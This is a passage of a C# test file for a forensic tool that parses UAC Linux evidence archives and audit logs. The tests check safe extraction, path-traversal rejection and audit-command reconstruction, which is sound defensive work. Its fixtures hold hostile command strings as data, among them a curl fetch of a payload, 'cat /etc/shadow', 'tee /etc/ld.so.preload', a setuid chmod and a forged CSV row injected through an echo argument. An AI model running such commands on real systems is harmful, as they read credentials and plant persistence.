                if (accountsCsv.IndexOf("redacted-hash", StringComparison.Ordinal) >= 0 ||
                    accountsCsv.IndexOf("forged-archive-user", StringComparison.Ordinal) >= 0)
                    return false;
                if (c.Artifacts == null || !c.Artifacts.Keys.Any(x => x.EndsWith("update-agent.service", StringComparison.OrdinalIgnoreCase))) return false;
                if (!c.Artifacts.Keys.Any(x => string.Equals(Path.GetFileName(x), ArtifactNames.UacArchiveEntriesCsv, StringComparison.OrdinalIgnoreCase))) return false;

                FactStore store = FactStore.BuildFromCase(c);
                c.FactStore = store;
                if (store == null || store.Facts == null) return false;
                if (!store.Facts.Any(x => x.Source == UacEvidenceIndexNormalizer.SourceName && HasEntity(x, "Hash", c.EvidenceFiles[0].Sha256))) return false;
                if (!store.Facts.Any(x => x.Source == UacAccountNormalizer.SourceName && HasEntity(x, "User", "alice"))) return false;
                Fact shell = store.Facts.FirstOrDefault(x => x.Source == UacShellHistoryNormalizer.SourceName &&
                    HasEntity(x, "CommandLine", "curl https://example.test/payload"));
                if (shell == null || shell.Time.Year < 2026) return false;
                if (!store.Facts.Any(x => x.Source == UacAuthEventNormalizer.SourceName && HasEntity(x, "RemoteIP", "203.0.113.77"))) return false;
                if (!store.Facts.Any(x => x.Source == UacNetworkConnectionNormalizer.SourceName && HasEntity(x, "ProcessName", "curl"))) return false;
                if (!store.Facts.Any(x => x.Source == UacPersistenceNormalizer.SourceName &&
                    HasEntity(x, "ServiceName", "update-agent.service") &&
                    HasEntity(x, "Path", "/tmp/update-agent"))) return false;
                if (!store.Facts.Any(x => x.Source == UacPackageNormalizer.SourceName &&
                    HasEntity(x, "ProductName", "curl") &&
                    HasEntity(x, "ProductVersion", "8.10.1-1"))) return false;
                if (!store.Facts.Any(x => x.Source == UacWebServerEventNormalizer.SourceName &&
                    HasEntity(x, "RemoteIP", "203.0.113.77") &&
                    HasEntity(x, "RequestTarget", "/payload"))) return false;

                SummaryPayload summary = AnalysisCli.BuildHeadlessSummary(c);
                string json = SummaryExport.Serialize(summary);
                string fullLogPath = Path.Combine(work, "uac-full-log.json");
                FactStorePersistence.ExportFullLogJson(new CaseData[] { c }, fullLogPath);
                string fullLog = File.ReadAllText(fullLogPath);
                if (json.IndexOf("\"source_format\":\"tar.gz\"", StringComparison.Ordinal) < 0) throw new InvalidOperationException("summary source_format missing");
                if (json.IndexOf("\"uac\":", StringComparison.Ordinal) < 0) throw new InvalidOperationException("summary UAC metadata missing");
                if (json.IndexOf("\"source_evidence_sha256\":", StringComparison.Ordinal) < 0) throw new InvalidOperationException("summary archive hash missing");
                if (fullLog.IndexOf("\"source_format\":\"tar.gz\"", StringComparison.Ordinal) < 0) throw new InvalidOperationException("full log source_format missing");
                if (fullLog.IndexOf(UacShellHistoryNormalizer.SourceName, StringComparison.Ordinal) < 0) throw new InvalidOperationException("full log shell facts missing");
                if (fullLog.IndexOf(UacPersistenceNormalizer.SourceName, StringComparison.Ordinal) < 0) throw new InvalidOperationException("full log persistence facts missing");
                if (fullLog.IndexOf(UacPackageNormalizer.SourceName, StringComparison.Ordinal) < 0) throw new InvalidOperationException("full log package facts missing");
                if (fullLog.IndexOf(UacWebServerEventNormalizer.SourceName, StringComparison.Ordinal) < 0) throw new InvalidOperationException("full log web facts missing");
                if (fullLog.IndexOf(UacEvidenceIndexNormalizer.SourceName, StringComparison.Ordinal) < 0) throw new InvalidOperationException("full log evidence facts missing");
                return true;
            }
            finally
            {
                if (!string.IsNullOrEmpty(extractedCache)) TryDeleteDir(extractedCache);
                TryDeleteDir(work);
            }
        }

        // Names that are legal on Linux. One of them must not make the whole archive fail to load.
        private static bool ArchiveIntake_hostile_names_do_not_block_load()
        {
            const string home = "[root]/home/x/";
            string longDir = new string('h', 110) + "/" + new string('i', 110) + "/";
            var cases = new[] {
                new { Names = new[] { "./", "./" + home + "ok" }, Files = 1, Conflicts = 0, Expect = home + "ok" },
                new { Names = new[] { home + "a\\..\\b" }, Files = 1, Conflicts = 0, Expect = home + "a%005C..%005Cb" },
                new { Names = new[] { home + "\\etc" }, Files = 1, Conflicts = 0, Expect = home + "%005Cetc" },
                new { Names = new[] { home + "A", home + "a/", home + "a/f" }, Files = 2, Conflicts = 2, Expect = home + "A" },
                new { Names = new[] { home + "a/", home + "a/f", home + "A" }, Files = 2, Conflicts = 1, Expect = home + "a/f" },
                new { Names = new[] { home + " ", home + "d /f", home + "e" }, Files = 3, Conflicts = 0, Expect = home + "%0020" },
                new { Names = new[] { home + "n\n", home + "\n" }, Files = 2, Conflicts = 0, Expect = home + "n%000A" },
                new { Names = new[] { home + "CON .txt", home + "nul .x", home + "COM\u00B9" }, Files = 3, Conflicts = 0, Expect = home + "%005FCON .txt" },
                new { Names = new[] { home + "d\u00A0/f", home + "e/\u00A0", home + "q\u0085/e/f", home + "g\u3000" }, Files = 4, Conflicts = 0, Expect = home + "d%00A0/f" },
                new { Names = new[] { home + "NUL\u00A0.x" }, Files = 1, Conflicts = 0, Expect = home + "%005FNUL\u00A0.x" },
                new { Names = new[] { home + "B/", home + "B/one", home + "b/", home + "b/two", home + "b/sub/three" }, Files = 3, Conflicts = 1, Expect = home + "B/one" },
                new { Names = new[] { home + "P/x/one", home + "p/x/two" }, Files = 2, Conflicts = 1, Expect = home + "P/x/one" },
                new { Names = new[] { ArtifactNames.UacArchiveEntriesCsv, ArtifactNames.UacArchiveEntriesCsv.ToUpperInvariant() + "/x" }, Files = 2, Conflicts = 1, Expect = "" },
                new { Names = new[] { home + new string('u', 130) + ".service" }, Files = 1, Conflicts = 0, Expect = "" },
                new { Names = new[] { home + "old/" }, Files = 0, Conflicts = 0, Expect = "" },
                new { Names = new[] { longDir + new string('d', 50) + "/", longDir + new string('e', 56) + ".txt", longDir + new string('e', 56) + ".txt",
                    longDir + "y." + new string('z', 56), longDir + "y." + new string('z', 56) }, Files = 4, Conflicts = 2, Expect = "" },
            };
            string work = CreateTempDir("ircol_names_");
            try
            {
                for (int c = 0; c < cases.Length; c++)
                {
                    string archive = Path.Combine(work, c + ".tar.gz"), target = Path.Combine(work, c + "_");
                    if (target.Length < 119) target += new string('x', 119 - target.Length);
                    using (FileStream file = File.Create(archive))
                    using (GZipStream gzip = new GZipStream(file, CompressionMode.Compress))
                    {
                        WriteTarFile(gzip, "[root]/var/log/auth.log", new byte[] { 1 });
                        // Long directories are written without a trailing slash, "old/" as a regular entry with one.
                        foreach (string name in cases[c].Names)
                        {
                            bool directory = name.EndsWith("/") && !name.EndsWith("old/");
                            WriteTarEntry(gzip, "PaxHeader", BuildPaxRecord("path", directory && name.Length > 200 ? name.TrimEnd('/') : name), 'x');
                            WriteTarEntry(gzip, "entry", directory || name.EndsWith("/") ? new byte[0] : Encoding.UTF8.GetBytes(name), directory ? '5' : '0');
                        }
                        gzip.Write(new byte[1024], 0, 1024);
                    }
                    ArchiveExtractionResult result = ArchiveIntake.ExtractSafely(archive, target);
                    string label = "case " + c + ": " + string.Join(" ; ", result.Entries.Select(e => e.ExtractedPath).ToArray());
                    if (result.ExtractedFiles != cases[c].Files + 1 || result.NameConflicts != cases[c].Conflicts)
                        throw new InvalidOperationException(label + " files " + result.ExtractedFiles + " conflicts " + result.NameConflicts);
                    if (cases[c].Expect != "" && !result.Entries.Any(e => e.ExtractedPath == cases[c].Expect)) throw new InvalidOperationException(label);
                    // Every file keeps its own content and its exact original name in the index.
                    foreach (ArchiveEntryRecord entry in result.Entries.Where(e => e.EntryType == "file").Skip(1))
                        if (File.ReadAllText(Path.Combine(target, entry.ExtractedPath)) != entry.OriginalPath || !cases[c].Names.Contains(entry.OriginalPath))
                            throw new InvalidOperationException(label + " content of " + entry.OriginalPath);
                }

                // Every index row is one line, and a relocated name with a newline or a literal %000A maps back.
                string lines = Path.Combine(work, "lines.tar.gz"), linesTarget = Path.Combine(work, "lines");
                string[] moved = { longDir + "a\nb,x/system.journal", longDir + "a%000Ab/system.journal", longDir + "a%000Ab\nc/system.journal" };
                using (FileStream file = File.Create(lines))
                using (GZipStream gzip = new GZipStream(file, CompressionMode.Compress))
                {
                    foreach (string name in moved) WriteTarFile(gzip, name, new byte[] { 1 });
                    gzip.Write(new byte[1024], 0, 1024);
                }
                ArchiveIntake.ExtractSafely(lines, linesTarget);
                if (File.ReadAllLines(Path.Combine(linesTarget, ArtifactNames.UacArchiveEntriesCsv)).Length != 4) throw new InvalidOperationException("index lines");
                var mapped = ArchiveIntake.ReadRelocatedPaths(linesTarget).Values.ToList();
                if (mapped.Count != 3 || !mapped.Contains(longDir + "a%0025000Ab%000Ac/system.journal") || !mapped.Contains(longDir + "a%000Ab,x/system.journal") || !mapped.Contains(longDir + "a%0025000Ab/system.journal"))
                    throw new InvalidOperationException("index round trip: " + string.Join(" ", mapped.ToArray()));

                // Many copies of one name must not probe all earlier numbers again.
                using (FileStream file = File.Create(lines))
                using (GZipStream gzip = new GZipStream(file, CompressionMode.Compress))
                {
                    for (int i = 0; i < 1500; i++) WriteTarEntry(gzip, "same.txt", new byte[0], '0');
                    gzip.Write(new byte[1024], 0, 1024);
                }
                ArchiveExtractionResult copies = ArchiveIntake.ExtractSafely(lines, Path.Combine(work, "copies"));
                if (copies.ExtractedFiles != 1500 || copies.NameConflicts != 1499 || copies.NextDuplicate.Values.Single() != 1499) throw new InvalidOperationException("copies");

                // An unknown entry type that is a control character also stays on one line.
                using (FileStream file = File.Create(lines))
                using (GZipStream gzip = new GZipStream(file, CompressionMode.Compress))
                {
                    WriteTarEntry(gzip, "a", new byte[0], '0');
                    WriteTarEntry(gzip, "b", new byte[0], '\n');
                    gzip.Write(new byte[1024], 0, 1024);
                }
                ArchiveIntake.ExtractSafely(lines, Path.Combine(work, "types"));
                if (File.ReadAllLines(Path.Combine(work, "types", ArtifactNames.UacArchiveEntriesCsv)).Length != 3) throw new InvalidOperationException("entry type line");

                // A backslash in a ZIP separates folders, unless that reading gives "..".
                string zip = Path.Combine(work, "names.zip"), zipTarget = Path.Combine(work, "zip");
                using (FileStream file = File.Create(zip))
                using (ZipArchive archive = new ZipArchive(file, ZipArchiveMode.Create))
                    foreach (string name in new[] { "win\\a.txt", home + "a\\..\\b", "evil\\" })
                        using (Stream output = archive.CreateEntry(name).Open()) output.WriteByte(1);
                string paths = string.Join(" ", ArchiveIntake.ExtractSafely(zip, zipTarget).Entries.Select(e => e.ExtractedPath).ToArray());
                if (paths != "win/a.txt " + home + "a%005C..%005Cb evil%005C") throw new InvalidOperationException("zip: " + paths);

                CaseData loaded = CaseManager.LoadCase(Path.Combine(work, "3.tar.gz"));
                try
                {
                    if (!loaded.LoadWarnings.Any(w => w.StartsWith("Archive: 2 name conflict(s)"))) throw new InvalidOperationException("no name conflict warning");
                }
                finally { CaseManager.RemoveCase(loaded); }

                foreach (string bad in new[] { "../x", home + "../../x", "/etc/x", ".." })
                {
                    string archive = Path.Combine(work, "bad.tar.gz");
                    using (FileStream file = File.Create(archive))
                    using (GZipStream gzip = new GZipStream(file, CompressionMode.Compress))
                    {
                        WriteTarFile(gzip, bad, new byte[] { 1 });
                        gzip.Write(new byte[1024], 0, 1024);
                    }
                    bool rejected = false;
                    try { ArchiveIntake.ExtractSafely(archive, Path.Combine(work, "bad")); }
                    catch (InvalidDataException) { rejected = true; }
                    if (!rejected) throw new InvalidOperationException("accepted " + bad);
                }
                return true;
            }
            finally { TryDeleteDir(work); }
        }

        // A folder around the collection must not cost persistence rows, also when long paths were relocated.
        private static bool LoadCase_enters_wrapper_folder_with_relocated_files()
        {
            string work = CreateTempDir("ircol_wrap_");
            string deep = "[root]/home/x/" + new string('p', 110) + "/" + new string('q', 110) + "/f.journal";
            string cron = "[root]/etc/cron.d/job";
            try
            {
                foreach (string[] top in new[] { new[] { "" }, new[] { "host1/" }, new[] { "./host1/" }, new[] { "a-very-long-wrapper-folder-name-0123456789/" }, new[] { "host1/", "host2/" } })
                {
                    string archive = Path.Combine(work, Guid.NewGuid().ToString("N") + ".tar.gz");
                    using (FileStream file = File.Create(archive))
                    using (GZipStream gzip = new GZipStream(file, CompressionMode.Compress))
                    {
                        foreach (string prefix in top)
                        {
                            WriteTarFile(gzip, prefix + "uac.log", Encoding.UTF8.GetBytes("UAC"));
                            WriteTarFile(gzip, prefix + cron, Encoding.UTF8.GetBytes("* * * * * root /tmp/x\n"));
                            WriteTarFile(gzip, prefix + deep, new byte[] { 1 });
                        }
                        gzip.Write(new byte[1024], 0, 1024);
                    }
                    CaseData loaded = CaseManager.LoadCase(archive);
                    try
                    {
                        string label = string.Join(" ", top) + " -> " + loaded.EvidencePath;
                        bool entered = top.Length == 1 && !top[0].StartsWith("a-very");
                        string persistence = Path.Combine(loaded.AnalysisPath, ArtifactNames.UacPersistenceCsv);
                        if (File.Exists(persistence) != entered || (entered && !File.ReadAllText(persistence).Contains("/tmp/x"))) throw new InvalidOperationException("persistence " + label);
                        if (loaded.LoadWarnings.Any(w => w.StartsWith("The collection is not at the top")) == entered) throw new InvalidOperationException("warning " + label);
                        // No file leaves the evidence, and the original path agrees with the files that stayed.
                        if (Directory.GetFiles(loaded.EvidencePath, "f.journal", SearchOption.AllDirectories).Length != top.Length) throw new InvalidOperationException("relocated file " + label);
                        if (entered && ArchiveIntake.ReadRelocatedPaths(loaded.EvidencePath).Values.Single() != deep) throw new InvalidOperationException("original path " + label);
                        // Every file row of the index names a file below the folder of the index.
                        string index = Directory.GetFiles(loaded.CachePath, ArtifactNames.UacArchiveEntriesCsv, SearchOption.AllDirectories).Single();
                        var rows = File.ReadAllLines(index).Skip(1).Select(l => CsvUtils.SplitLine(l)).ToList();
                        if (rows.Count != 3 * top.Length || rows.Any(r => !File.Exists(Path.Combine(Path.GetDirectoryName(index), r[1])))) throw new InvalidOperationException("index rows " + label);
                        if (top[0] != "host1/" || top.Length != 1) continue;

                        // The same result after the folder was copied under another name, and a folder is never changed.
                        string copy = Path.Combine(work, "case42"), parent = Path.Combine(work, "input");
                        Directory.Move(loaded.EvidencePath, copy);
                        if (ArchiveIntake.ReadRelocatedPaths(copy).Values.Single() != deep) throw new InvalidOperationException("renamed folder");
                        Directory.CreateDirectory(Path.Combine(parent, "host1", "[root]"));
                        Directory.CreateDirectory(Path.Combine(parent, ArchiveIntake.LongPathFolder, "x"));
                        File.WriteAllText(Path.Combine(parent, "host1", "uac.log"), "UAC");
                        CaseData folder = CaseManager.LoadCaseFromFolder(parent);
                        try
                        {
                            if (folder.EvidencePath != parent || !Directory.Exists(Path.Combine(parent, ArchiveIntake.LongPathFolder, "x")) ||
                                !folder.LoadWarnings.Any(w => w.StartsWith("The collection is not at the top"))) throw new InvalidOperationException("folder input");
                        }
                        finally { CaseManager.RemoveCase(folder); }

                        // A failed move leaves everything in place.
                        string failed = Path.Combine(work, "failed"), wrapper = Path.Combine(failed, "host1");
                        ArchiveIntake.ExtractSafely(archive, failed);
                        string locked = Directory.GetFiles(Path.Combine(failed, ArchiveIntake.LongPathFolder), "*", SearchOption.AllDirectories).Single();
                        using (new FileStream(locked, FileMode.Open, FileAccess.Read, FileShare.Read))
                            if (ArchiveIntake.TryMoveIntoWrapper(failed, wrapper)) throw new InvalidOperationException("moved a locked folder");
                        if (!File.Exists(locked) || File.Exists(Path.Combine(wrapper, ArtifactNames.UacArchiveEntriesCsv)) ||
                            ArchiveIntake.ReadRelocatedPaths(failed).Values.Single() != "host1/" + deep) throw new InvalidOperationException("failed move");
                    }
                    finally { CaseManager.RemoveCase(loaded); }
                }

                // Links keep their status, also next to the wrapper. A second host that exists only in relocated paths stops the move.
                foreach (bool second in new[] { false, true })
                {
                    string archive = Path.Combine(work, "links.tar.gz"), target = Path.Combine(work, second ? "two" : "one");
                    using (FileStream file = File.Create(archive))
                    using (GZipStream gzip = new GZipStream(file, CompressionMode.Compress))
                    {
                        WriteTarFile(gzip, "host1/uac.log", Encoding.UTF8.GetBytes("UAC"));
                        WriteTarFile(gzip, (second ? "host2/" : "host1/") + deep, new byte[] { 1 });
                        WriteTarEntry(gzip, "PaxHeader", BuildPaxRecord("path", "host1/" + deep + ".link"), 'x');
                        WriteTarEntry(gzip, "link", new byte[0], '2');
                        WriteTarEntry(gzip, "latest", new byte[0], '2');
                        gzip.Write(new byte[1024], 0, 1024);
                    }
                    ArchiveIntake.ExtractSafely(archive, target);
                    string wrapper = Path.Combine(target, "host1");
                    if (ArchiveIntake.TryMoveIntoWrapper(target, wrapper) == second) throw new InvalidOperationException("wrapper with second host " + second);
                    string restored = ArchiveIntake.ReadRelocatedPaths(second ? target : wrapper).Values.First();
                    if (restored != (second ? "host2/" : "") + deep) throw new InvalidOperationException("restored " + restored);
                    if (second) continue;
                    var rows = File.ReadAllLines(Path.Combine(wrapper, ArtifactNames.UacArchiveEntriesCsv)).Select(l => CsvUtils.SplitLine(l)).ToList();
                    if (rows[2][5] != "renamed-for-windows;in-wrapper" || rows[3][5] != "link-indexed;in-wrapper" || rows[4][1] != "../latest" || rows[4][5] != "link-indexed")
                        throw new InvalidOperationException("status " + string.Join(" ", rows.Select(r => r[1] + "=" + r[5]).ToArray()));
                }
                return true;
            }
            finally { TryDeleteDir(work); }
        }

        private static bool Csv_line_breaks_do_not_start_rows()
        {
            if (CsvUtils.EscapeField("a\r\nb,\"c\"\n") != "\"a\\r\\nb,\"\"c\"\"\\n\"") return false;
            if (CsvUtils.EncodeQuotedLineBreaks("a,b\r\n\"x\r\ny \"\"q\"\"\n\",\"z\"\r\n") != "a,b\r\n\"x\\r\\ny \"\"q\"\"\\n\",\"z\"\r\n") return false;
            string work = Path.Combine(Path.GetTempPath(), "csvbreak" + Guid.NewGuid().ToString("N"));
            CaseData loaded = null;
            try
            {
                string audit = Path.Combine(work, "in", "[root]", "var", "log", "audit");
                Directory.CreateDirectory(audit);
                File.WriteAllText(Path.Combine(work, "in", "uac.log"), "UAC");
                // Any user can run echo with an argument that contains a whole row.
                string forged = "x\n2026-01-02T03:04:05Z,9:9,EXECVE,ProcessExecutionObserved,success,59,/usr/bin/tee,tee /etc/ld.so.preload,/,,0,0,0,7,1,1,pts0\ny";
                Func<string, string> hex = s => BitConverter.ToString(Encoding.UTF8.GetBytes(s)).Replace("-", "");
                File.WriteAllText(Path.Combine(audit, "audit.log"),
                    "type=SYSCALL msg=audit(1767323045.100:5): syscall=59 success=yes ppid=1 pid=2 uid=1000 euid=1000 tty=pts0 ses=7 comm=\"echo\" exe=\"/usr/bin/echo\"\n" +
                    "type=EXECVE msg=audit(1767323045.100:5): argc=2 a0=\"echo\" a1=" + hex(forged) + "\n" +
                    "type=SYSCALL msg=audit(1767323046.100:6): syscall=59 success=yes ppid=1 pid=3 uid=1000 euid=1000 tty=pts0 ses=7 comm=\"sh\" exe=\"/usr/bin/dash\"\n" +
                    "type=PROCTITLE msg=audit(1767323046.100:6): proctitle=" + hex("sh\0-c\0cat /etc/shadow\necho \\n") + "\n" +
                    "type=SYSCALL msg=audit(1767323047.100:7): syscall=59 success=yes ppid=1 pid=4 uid=1000 euid=1000 tty=pts0 ses=7 comm=\"tee\" exe=\"/usr/bin/tee\"\n" +
                    "type=PROCTITLE msg=audit(1767323047.100:7): proctitle=" + hex("tee /etc/ld.so.preload") + "\n");
                loaded = CaseManager.LoadCaseFromFolder(Path.Combine(work, "in"));
                var rows = CorrelationCsvHelper.ReadCsv(Path.Combine(loaded.AnalysisPath, ArtifactNames.UacAuditEventsCsv));
                if (rows.Count != 3 || rows.Any(r => r["RealUserId"] != "1000")) throw new InvalidOperationException("rows " + rows.Count);
                if (!rows[0]["CommandLine"].StartsWith("echo \"x\\n2026", StringComparison.Ordinal)) throw new InvalidOperationException(rows[0]["CommandLine"]);
                if (rows[1]["CommandLine"] != "sh -c \"cat /etc/shadow\\necho \\\\n\"") throw new InvalidOperationException(rows[1]["CommandLine"]);
                // One argument that contains a space is not a program with an operand.
                if (rows[2]["CommandLine"] != "\"tee /etc/ld.so.preload\"") throw new InvalidOperationException(rows[2]["CommandLine"]);
                return true;
            }
            finally
            {
                if (loaded != null) CaseManager.RemoveCase(loaded);
                TryDeleteDir(work);
            }
        }

        private static bool Audit_split_arguments_are_joined()
        {
            string work = Path.Combine(Path.GetTempPath(), "auditsplit" + Guid.NewGuid().ToString("N"));
            CaseData loaded = null;
            try
            {
                string audit = Path.Combine(work, "in", "[root]", "var", "log", "audit");
                Directory.CreateDirectory(audit);
                File.WriteAllText(Path.Combine(work, "in", "uac.log"), "UAC");
                string script = "cat /etc/shadow \u4e2d" + new string(' ', 4000) + "; id";
                string hex = BitConverter.ToString(Encoding.UTF8.GetBytes(script)).Replace("-", "");
                string cwd = BitConverter.ToString(Encoding.UTF8.GetBytes("/tmp/x; source=forged; 5%")).Replace("-", "");
                const string call = "syscall=59 success=yes ppid=1 pid=2 uid=0 euid=0 tty=pts0 ses=7 comm=\"bash\" exe=\"/usr/bin/bash\"\n";
                File.WriteAllText(Path.Combine(audit, "audit.log"),
                    "type=SYSCALL msg=audit(1767323045.100:5): " + call +
                    // The first part ends inside the three bytes of one character.
                    "type=EXECVE msg=audit(1767323045.100:5): argc=3 a0=\"bash\" a1=\"-c\" a2_len=" + hex.Length + " a2[0]=" + hex.Substring(0, 34) + "\n" +
                    "type=EXECVE msg=audit(1767323045.100:5): a2[1]=" + hex.Substring(34) + "\n" +
                    "type=CWD msg=audit(1767323045.100:5): cwd=" + cwd + "\n" +
                    "type=SYSCALL msg=audit(1767323046.100:6): " + call +
                    "type=EXECVE msg=audit(1767323046.100:6): argc=4 a0=\"bash\" a1=\"-c\" a2[0]=\"" + new string('a', 7000) + "\" a2[1]=\"b\"\n" +
                    "type=SYSCALL msg=audit(1767323047.100:7): " + call +
                    "type=EXECVE msg=audit(1767323047.100:7): argc=4 a0=\"chmod\" a1=\"4755\" a2[0]=\"4141\" a2[1]=\"4141\" a3=2F746D702F6120622E7368\n" +
                    "type=EXECVE msg=audit(1767323047.100:7): a0=\"chmod\" a\u0661=\"x\" a\u0661[\u0660]=\"x\"\n" +
                    "type=EXECVE msg=audit(1767323047.100:7): a2[1]=\"4141\"\n" +
                    // Quoted and encoded parts, text added by auditd, a missing argument, and two hosts with equal event numbers.
                    "type=EXECVE msg=audit(1767323048.100:8): argc=2 a0=\"echo\" a1[0]=\"abc\" a1[1]=20646566\u001da1=\"evil\"\n" +
                    "type=EXECVE msg=audit(1767323049.100:9): argc=2 a0=\"sh\" a2=\"-c\"\n" +
                    "node=hostA type=EXECVE msg=audit(1767323050.100:10): argc=1 a0=\"echo\"\n" +
                    "node=hostB type=EXECVE msg=audit(1767323050.100:10): argc=1 a0=\"id\"\n" +
                    "type=SYSCALL msg=audit(1767323050.200:10): uid=1000 cwd=\"/tmp/\\\" exe=\"/usr/bin/id\"\n" +
                    "type=EXECVE msg=audit(1767323051.100:11): argc=2 a0=\"" + new string('\\', 5001) + "\" a1=\"" + new string('\\', 5001) + "\n" +
                    "type=EXECVE msg=audit(1767323052.100:12): argc=1 " + new string('A', 1000000) + "\n");
                var watch = Stopwatch.StartNew();
                loaded = CaseManager.LoadCaseFromFolder(Path.Combine(work, "in"));
                var rows = CorrelationCsvHelper.ReadCsv(Path.Combine(loaded.AnalysisPath, ArtifactNames.UacAuditEventsCsv));
                if (watch.Elapsed.TotalSeconds > 30) throw new InvalidOperationException("slow");
                var commands = rows.Select(r => r["CommandLine"]).ToList();
                if (commands.Count != 10 || rows[7]["WorkingDirectory"] != "/tmp/\\" || rows[7]["Executable"] != "/usr/bin/id" || commands[3] != "echo \"abc def\"" || commands[4] != "sh -c" || commands[5] != "echo" || commands[6] != "id") throw new InvalidOperationException(string.Join("|", commands.Skip(3).Take(4).ToArray()));
                if (rows[3]["Details"].Contains("incomplete") || !rows[4]["Details"].Contains("incomplete") || !rows[9]["Details"].Contains("incomplete")) throw new InvalidOperationException("argument numbers");
                if (rows[2]["CommandLine"] != "chmod 4755 41414141 \"/tmp/a b.sh\"") throw new InvalidOperationException("quoted " + rows[2]["CommandLine"]);
                if (rows[0]["CommandLine"] != "bash -c \"" + script + "\"") throw new InvalidOperationException("joined");
                if (rows[0]["Details"].Contains("arguments_incomplete")) throw new InvalidOperationException("complete");
                if (rows[1]["CommandLine"] != "bash -c " + new string('a', 7000) + "b" || !rows[1]["Details"].Contains("; arguments_incomplete=1")) throw new InvalidOperationException("incomplete");
                string details = UacAuditEventNormalizer.ToFacts(Path.Combine(loaded.AnalysisPath, ArtifactNames.UacAuditEventsCsv))[0].Details;
                if (!details.Contains("; cwd=/tmp/x%3B source=forged%3B 5%25; ")) throw new InvalidOperationException(details);
                return true;
            }
            finally
            {
                if (loaded != null) CaseManager.RemoveCase(loaded);
                TryDeleteDir(work);
            }
        }

        private static bool ArchiveIntake_rejects_tar_path_traversal()
        {
            string work = Path.Combine(Path.GetTempPath(), "ircol_tar_guard_" + Guid.NewGuid().ToString("N"));
            string archive = Path.Combine(work, "bad.tar.gz");
            string destination = Path.Combine(work, "out");
            try
            {
                Directory.CreateDirectory(work);
                WriteSingleTarGzEntry(archive, "../escaped.txt", Encoding.UTF8.GetBytes("should-not-extract"));
                bool rejected = false;
                try { ArchiveIntake.ExtractSafely(archive, destination); }
                catch (InvalidDataException) { rejected = true; }
                return rejected && !File.Exists(Path.Combine(work, "escaped.txt"));
            }
            catch
            {
                return false;
            }
            finally
            {
                TryDeleteDir(work);
            }
        }

        private static bool FixtureCorpus_committed_files_match_builder_and_parse_as_expected()
        {
            var sb = new StringBuilder();
            int failed = FixtureCorpus.Validate(sb);
            // Surface the per-fixture detail under this test only when something fails.
            if (failed != 0) Console.Write(sb.ToString());
            return failed == 0;
        }

        // Build a minimal MS-SHLLINK LNK (header + LinkInfo, no IDList) carrying a LocalBasePath.
        internal static byte[] BuildLnkFixture(string path, bool unicode)
        {
            var header = new byte[76];
            BitConverter.GetBytes(0x4C).CopyTo(header, 0x00);                                  // HeaderSize
            new Guid("00021401-0000-0000-C000-000000000046").ToByteArray().CopyTo(header, 0x04); // LinkCLSID
            BitConverter.GetBytes(0x00000002).CopyTo(header, 0x14);                            // LinkFlags = HasLinkInfo

            byte[] pathBytes = unicode ? Encoding.Unicode.GetBytes(path + "\0") : Encoding.ASCII.GetBytes(path + "\0");
            int linkInfoHeaderSize = unicode ? 0x24 : 0x1C;
            int pathOffset = linkInfoHeaderSize;
            int linkInfoSize = linkInfoHeaderSize + pathBytes.Length;

            var li = new byte[linkInfoSize];
            BitConverter.GetBytes(linkInfoSize).CopyTo(li, 0x00);
            BitConverter.GetBytes(linkInfoHeaderSize).CopyTo(li, 0x04);
            BitConverter.GetBytes(0x00000001).CopyTo(li, 0x08);                                // VolumeIDAndLocalBasePath
            if (unicode) BitConverter.GetBytes(pathOffset).CopyTo(li, 0x1C);                   // LocalBasePathOffsetUnicode
            else BitConverter.GetBytes(pathOffset).CopyTo(li, 0x10);                           // LocalBasePathOffset (ANSI)
            pathBytes.CopyTo(li, pathOffset);

            var all = new byte[header.Length + li.Length];
            header.CopyTo(all, 0);
            li.CopyTo(all, header.Length);
            return all;
        }

        private static bool Tree_lnk_structured_metadata()
        {
            foreach (int drive in new[] { 2, 3, 5 })
            {
                byte[] b = new byte[160];
                Action<int,uint> put = (p,v) => Array.Copy(BitConverter.GetBytes(v),0,b,p,4);
                put(0,76); Array.Copy(new Guid("00021401-0000-0000-C000-000000000046").ToByteArray(),0,b,4,16);
                put(20,2); put(76,84); put(80,28); put(84,1); put(88,28); put(92,52); put(100,80);
                put(104,24); put(108,(uint)drive); put(112,0x12345678); put(116,16);
                Array.Copy(System.Text.Encoding.ASCII.GetBytes("VOL"),0,b,120,3);
                Array.Copy(System.Text.Encoding.ASCII.GetBytes("E:\\sample.txt"),0,b,128,13);
                var parsed = IR_Collect.Analysis.TreeLnkParser.Parse(b).Fields;
                if (!parsed.ContainsKey("Path") || parsed["VolumeSerial"] != "12345678") return false;
                if (parsed["DriveType"] != (drive==2?"removable":drive==5?"CD-ROM":"fixed")) return false;
                for(int n=0;n<160;n++) if(IR_Collect.Analysis.TreeLnkParser.Parse(b.Take(n).ToArray()).Fields.Count!=0)return false;
                byte[] invalidTime = (byte[])b.Clone();
                Array.Copy(BitConverter.GetBytes(long.MaxValue), 0, invalidTime, 28, 8);
                var result = IR_Collect.Analysis.TreeLnkParser.Parse(invalidTime).Fields;
                if (result.Count == 0 || result["TargetCreated"] != "") return false;
                byte[] pastEnd = (byte[])b.Clone();
                Array.Copy(BitConverter.GetBytes((uint)85), 0, pastEnd, 92, 4);
                if (IR_Collect.Analysis.TreeLnkParser.Parse(pastEnd).Fields.Count != 0) return false;
                byte[] joined = (byte[])b.Clone();
                joined[156] = (byte)'x';
                if (IR_Collect.Analysis.TreeLnkParser.Parse(joined).Fields["Path"] != @"E:\sample.txt\x") return false;
                byte[] oversize = new byte[1048577];
                Array.Copy(b, oversize, b.Length);
                if (IR_Collect.Analysis.TreeLnkParser.Parse(oversize).Fields.Count != 0) return false;
                byte[] atLimit = new byte[1048576];
                Array.Copy(b, atLimit, b.Length);
                if (IR_Collect.Analysis.TreeLnkParser.Parse(atLimit).Fields.Count == 0) return false;
                byte[] stringOverrun = b.Take(78).ToArray();
                Array.Copy(BitConverter.GetBytes((uint)132), 0, stringOverrun, 20, 4);
                stringOverrun[76] = 2;
                if (IR_Collect.Analysis.TreeLnkParser.Parse(stringOverrun).Fields.Count != 0) return false;
                put(76,uint.MaxValue); if(IR_Collect.Analysis.TreeLnkParser.Parse(b).Fields.Count!=0)return false;
            }
            byte[] unc = new byte[160];
            Action<int,uint> set = (p,v) => Array.Copy(BitConverter.GetBytes(v),0,unc,p,4);
            set(0,76); Array.Copy(new Guid("00021401-0000-0000-C000-000000000046").ToByteArray(),0,unc,4,16);
            set(20,2); set(76,84); set(80,28); set(84,2); set(96,28); set(100,76);
